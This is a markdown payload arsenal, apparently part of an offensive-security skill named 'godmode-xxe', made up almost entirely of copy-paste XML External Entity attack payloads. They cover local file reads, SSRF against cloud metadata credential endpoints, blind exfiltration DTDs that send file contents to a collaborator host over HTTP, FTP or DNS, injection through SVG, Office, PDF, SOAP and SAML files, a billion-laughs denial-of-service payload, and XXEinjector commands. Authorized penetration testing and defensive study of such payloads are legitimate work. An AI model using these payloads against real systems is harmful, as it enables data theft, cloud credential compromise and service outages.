# XXE Payload Arsenal — `godmode-xxe`

Exhaustive, copy-paste payload set. Authorized testing only. Pick by XXE class, egress situation, delivery format, and parser. `SKILL.md` carries the curated subset and methodology — this file is the long tail. Replace `<id>.oast.site` with your collaborator (Burp Collaborator / interactsh), and target benign files (`/etc/hostname`, `/etc/passwd`, a planted canary) for PoCs.

Legend: `%xx;` = parameter entity (required for OOB nesting); `&xx;` = general entity; `&#x25;` = literal `%` inside a nested definition.

---

## 1. Detection probes (is DTD/entity processing on?)

```xml
<!-- internal general entity canary — no egress, quietest first test -->
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY gm "GODMODE-CANARY"> ]>
<user><name>&gm;</name></user>
<!-- internal parameter entity (fires even when general entities are reflected elsewhere) -->
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY % p "x"> ]>
<user><name>probe</name></user>
<!-- XML declaration variants: some parsers only enable DTD without a standalone flag -->
<?xml version="1.0" encoding="UTF-8" standalone="no"?>
```
Reflection of `GODMODE-CANARY` ⇒ entities resolve ⇒ escalate to external.

## 2. In-band file read (content reflected in response)

```xml
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]><r>&xxe;</r>
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]><r>&xxe;</r>
<!-- Windows -->
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "file:///c:/windows/win.ini"> ]><r>&xxe;</r>
<!-- directory listing (netdoc / file on Java) -->
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "file:///"> ]><r>&xxe;</r>
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "netdoc:///etc/passwd"> ]><r>&xxe;</r>   <!-- Java -->
<!-- PUBLIC form (when SYSTEM keyword is filtered) -->
<!DOCTYPE r [ <!ENTITY xxe PUBLIC "-//A//B" "file:///etc/hostname"> ]><r>&xxe;</r>
```

### Scheme / wrapper variants (read files that break XML, or extend reach)

```xml
<!-- PHP: base64 so <, &, > in the file don't break the document -->
<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/var/www/html/config.php">
<!-- PHP: ROT13 / quoted-printable chains, and expect:// for RCE (if ext loaded) -->
<!ENTITY xxe SYSTEM "php://filter/read=string.rot13/resource=/etc/passwd">
<!ENTITY xxe SYSTEM "expect://id">
<!-- Java: jar:// extracts/stages files; can hold a connection open (DoS) -->
<!ENTITY xxe SYSTEM "jar:http://<id>.oast.site/x.jar!/file.txt">
<!-- gopher / ftp / http for SSRF or egress that only allows one scheme -->
<!ENTITY xxe SYSTEM "ftp://<id>.oast.site/%file;">
<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">
```

## 3. SSRF via XXE (reach internal / cloud metadata)

```xml
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/"> ]><r>&xxe;</r>
<!-- GCP (needs header normally; XXE often can't set it — note as reach proof) -->
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "http://metadata.google.internal/computeMetadata/v1/"> ]><r>&xxe;</r>
<!-- Azure IMDS / internal admin ports -->
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "http://127.0.0.1:8080/admin"> ]><r>&xxe;</r>
```
See `godmode-ssrf` for IMDSv2, redirect, and DNS-rebinding follow-ups.

## 4. Error-based exfiltration (no reflection, verbose errors)

```dtd
<!-- external DTD hosted on <id>.oast.site/err.dtd -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; err SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%err;
<!-- parser emits: "failed to load external entity file:///nonexistent/root:x:0:0:..." -->
```
```xml
<!-- fully local error-based (no outbound) — define the nested entities in the internal subset -->
<!DOCTYPE r [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % eval "<!ENTITY &#x25; err SYSTEM 'file:///nonexistent/%file;'>">
  %eval; %err;
]><r>x</r>
```

## 5. Blind OOB exfiltration (external DTD + parameter entities)

```xml
<!-- request to target -->
<?xml version="1.0"?>
<!DOCTYPE r [ <!ENTITY % ext SYSTEM "http://<id>.oast.site/x.dtd"> %ext; ]><r>x</r>
```
```dtd
<!-- x.dtd — HTTP exfil -->
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://<id>.oast.site/?x=%file;'>">
%eval;
%exfil;
```
```dtd
<!-- x.dtd — FTP exfil (works when HTTP egress blocked but FTP allowed; also handles longer data) -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'ftp://<id>.oast.site:2121/%file;'>">
%eval;
%exfil;
```
DNS-only egress: encode data into subdomain labels (`%file;.<id>.oast.site`) — mind the 63-char label / 253-char name limits; base64 then chunk.

## 6. Local DTD reuse (outbound fully blocked — GoSecure technique)

Repurpose a DTD already on disk; redefine one of its parameter entities to leak via error. Enumerate the on-disk DTD first.

```xml
<!-- RHEL/CentOS: /usr/share/yelp/dtd/docbookx.dtd overriding %ISOamso; -->
<!DOCTYPE r [
  <!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
  <!ENTITY % ISOamso '
    <!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
    <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///x/%file;&#x27;>">
    &#x25;eval; &#x25;error;
  '>
  %local_dtd;
]><r></r>
```

Common on-disk DTDs to probe: `/usr/share/yelp/dtd/docbookx.dtd` (`%ISOamso;`), `/usr/share/xml/fontconfig/fonts.dtd` (`%constant;`), `/usr/share/yelp/xslt/...`, and on Windows `C:\Windows\System32\...\*.dtd`. See PortSwigger's DTD list.

## 7. XInclude (no control over DOCTYPE)

```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</foo>
<!-- base64-encode an awkward file via XInclude + PHP filter -->
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="php://filter/convert.base64-encode/resource=/etc/passwd"/>
</foo>
<!-- SSRF form -->
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include href="http://169.254.169.254/latest/meta-data/"/>
</foo>
```

## 8. Delivery formats (XML hidden inside "non-XML" uploads)

### SVG (avatars, logos, SVG→PNG thumbnailers)

```xml
<?xml version="1.0"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]>
<svg xmlns="http://www.w3.org/2000/svg" width="200" height="40">
  <text x="0" y="20">&xxe;</text>
</svg>
<!-- blind OOB SVG (no visible render needed) -->
<!DOCTYPE svg [ <!ENTITY % ext SYSTEM "http://<id>.oast.site/x.dtd"> %ext; ]>
```

### OOXML — DOCX / XLSX / PPTX (ZIP of XML parts)

```bash
unzip doc.docx -d d/
# inject a DOCTYPE+entity at the top of the relevant part:
#   word/document.xml   (DOCX)   |   xl/workbook.xml / xl/sharedStrings.xml (XLSX)
#   ppt/presentation.xml (PPTX)  |   [Content_Types].xml (all)
# then rezip (store [Content_Types].xml first for strict parsers):
(cd d && zip -r -X ../evil.docx '[Content_Types].xml' && zip -r -X ../evil.docx .)
# or automate with oxml_xxe / docem
```
Inner part header to inject:
```xml
<?xml version="1.0"?>
<!DOCTYPE r [ <!ENTITY % ext SYSTEM "http://<id>.oast.site/x.dtd"> %ext; ]>
```

### PDF / XFA (Apache Tika CVE-2025-54988 class)

A PDF with an embedded XFA (XML Forms Architecture) form carries XML that a backend content-extraction/parsing pipeline (Tika, search indexers, DLP, AV) parses with a DTD-enabled parser. Place the external-entity/param-entity DTD inside the XFA `<template>`/`config` XML stream of the PDF, upload as a normal document, and watch the OAST channel. Treat any file-extraction/"preview"/indexing backend as an XML sink.

### SOAP

A DOCTYPE is only valid in the prolog, before the root element; one placed inside `<soap:Body>` is malformed and the parser stops before resolving anything. SOAP 1.1/1.2 also forbid DTDs in messages, so compliant stacks reject the prolog form too; it works only where the envelope reaches a DTD-enabled parser anyway.

```xml
<!-- (a) prolog DOCTYPE before the Envelope -->
<?xml version="1.0"?>
<!DOCTYPE soap:Envelope [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body><getUser><id>&xxe;</id></getUser></soap:Body>
</soap:Envelope>

<!-- (b) blind variant: external DTD, then the error-based pattern from section 4 -->
<?xml version="1.0"?>
<!DOCTYPE soap:Envelope [ <!ENTITY % ext SYSTEM "http://<id>.oast.site/x.dtd"> %ext; ]>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><ping/></soap:Body></soap:Envelope>

<!-- (c) XML carried as a string parameter and parsed again by the service: inner prolog DOCTYPE -->
<soap:Body><importXml><data><![CDATA[<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><r>&xxe;</r>]]></data></importXml></soap:Body>

<!-- (d) DTD refused: XInclude in a Body element (only if the stack processes XInclude) -->
<id xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/hostname"/></id>
```

Worked example (XBOW, 2025-06-30, Akamai CloudTest CVE-2025-49493): in-band probing gave only a parser error, CDATA and nested internal parameter-entity attempts failed, an interactsh hit showed the external DTD was fetched, and the error-based external-DTD pattern leaked the file in a "file not found" message across most `/concerto/services/*` SOAP endpoints. Vendor fix: DTD processing disabled.

### SAML (SSO)

```text
# 1. capture the ACS POST, grab SAMLResponse (base64, sometimes DEFLATE-compressed for Redirect binding)
# 2. base64 -d (and inflate for redirect binding) -> raw assertion XML
# 3. inject the DOCTYPE + entity in the prolog, before the root <samlp:Response> element (not inside the assertion)
# 4. re-compress (if redirect) + re-base64 + URL-encode; replay
#    Burp SAML Raider / samltool automate the decode/edit/encode loop
```

### RSS / Atom / UBL e-invoice / config import

Any importer that accepts a feed, invoice (UBL/PEPPOL/Factur-X), or config as XML is a sink — put the DOCTYPE in the prolog, before the root element, as in SOAP form (a).

### Schema references (DOCTYPE blocked, validation on)

```xml
<r xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xsi:noNamespaceSchemaLocation="http://<id>.oast.site/s.xsd">x</r>
```
A hit means the validator fetches external schemas; GeoTools `gt-xsd-core` (CVE-2025-30220) did so without the configured `EntityResolver`, turning it into XXE + SSRF.

## 9. Per-parser cheat notes

| Parser / stack | Default state | Notes |
|---|---|---|
| libxml2 (PHP/Nokogiri/lxml) | external entities **off** since 2.9.0, but `LIBXML_NOENT`/`LIBXML_DTDLOAD` re-enable | `php://filter` wrappers; `XML_PARSE_NONET` only blocks `http:` (use `ftp:`/local DTD) — PT Swarm. 2.13+ adds `XML_PARSE_NO_XXE` (PHP 8.4 `LIBXML_NO_XXE`), and builds may lack the built-in HTTP client, so a missing HTTP callback is weak evidence — fall back to error-based / local DTD |
| Xerces / Java (SAX/DOM/StAX) | often on in legacy config | `jar:`, `netdoc:`, `ftp:` schemes; param-entity OOB; JDK blocks remote-codebase by default |
| MSXML / .NET `XmlDocument` | `DtdProcessing` varies by version; old = on | `XmlResolver` must be nulled; SharePoint URL-parse-confusion (CVE-2024-30043) |
| Expat (Python stdlib) | no external entity or DTD fetching by default | entity-expansion DoS depends on the bundled Expat version; check `pyexpat.EXPAT_VERSION`; `defusedxml` optional |
| lxml (Python, libxml2) | `XMLParser()`: `resolve_entities='internal'` since 5.0, `no_network=True` | `iterparse()` and `ETCompatXMLParser()` still resolved external entities by default until **6.1.0** (CVE-2026-41066) — test Python XML import/stream endpoints for local file read |
| Java JAXP (JDK 22+) | `jdk.xml.dtd.support` defaults to `allow`; `javax.xml.accessExternal*` default `all` | a modern JDK alone is no sign of safety |

## 10. DoS (billion laughs / quadratic blowup) — GATED, lab-only

```xml
<!-- Exponential entity expansion — availability impact. DEMONSTRATE ONLY IN A LAB YOU OWN. -->
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
  <!-- ...chain lol4..lol9... -->
]>
<lolz>&lol9;</lolz>
<!-- "quadratic blowup" variant: one huge entity referenced thousands of times (defeats simple depth caps) -->
```
Never fire at production. Report as a finding; prove only in an owned lab with approval.

## 11. Tooling

```bash
# XXEinjector — automates file read / OOB / brute-force over a captured request
# Ruby XXEinjector.rb or the equivalent Python 3 XXEinjector.py (same options); FTP is the default OOB channel
ruby XXEinjector.rb --host=<your-ip> --httpport=8000 --file=req.txt --path=/etc --oob=http
ruby XXEinjector.rb --file=req.txt --brute=paths.txt --localdtd --phpfilter     # error-based local DTD, no egress
ruby XXEinjector.rb --host=<your-ip> --file=req.txt --path=/etc --2ndfile=req2.txt  # second-order
# oxml_xxe / docem — inject into OOXML/SVG/PDF office formats
# Burp: SAML Raider (SAML), Collaborator (OOB), active scan XXE checks
```
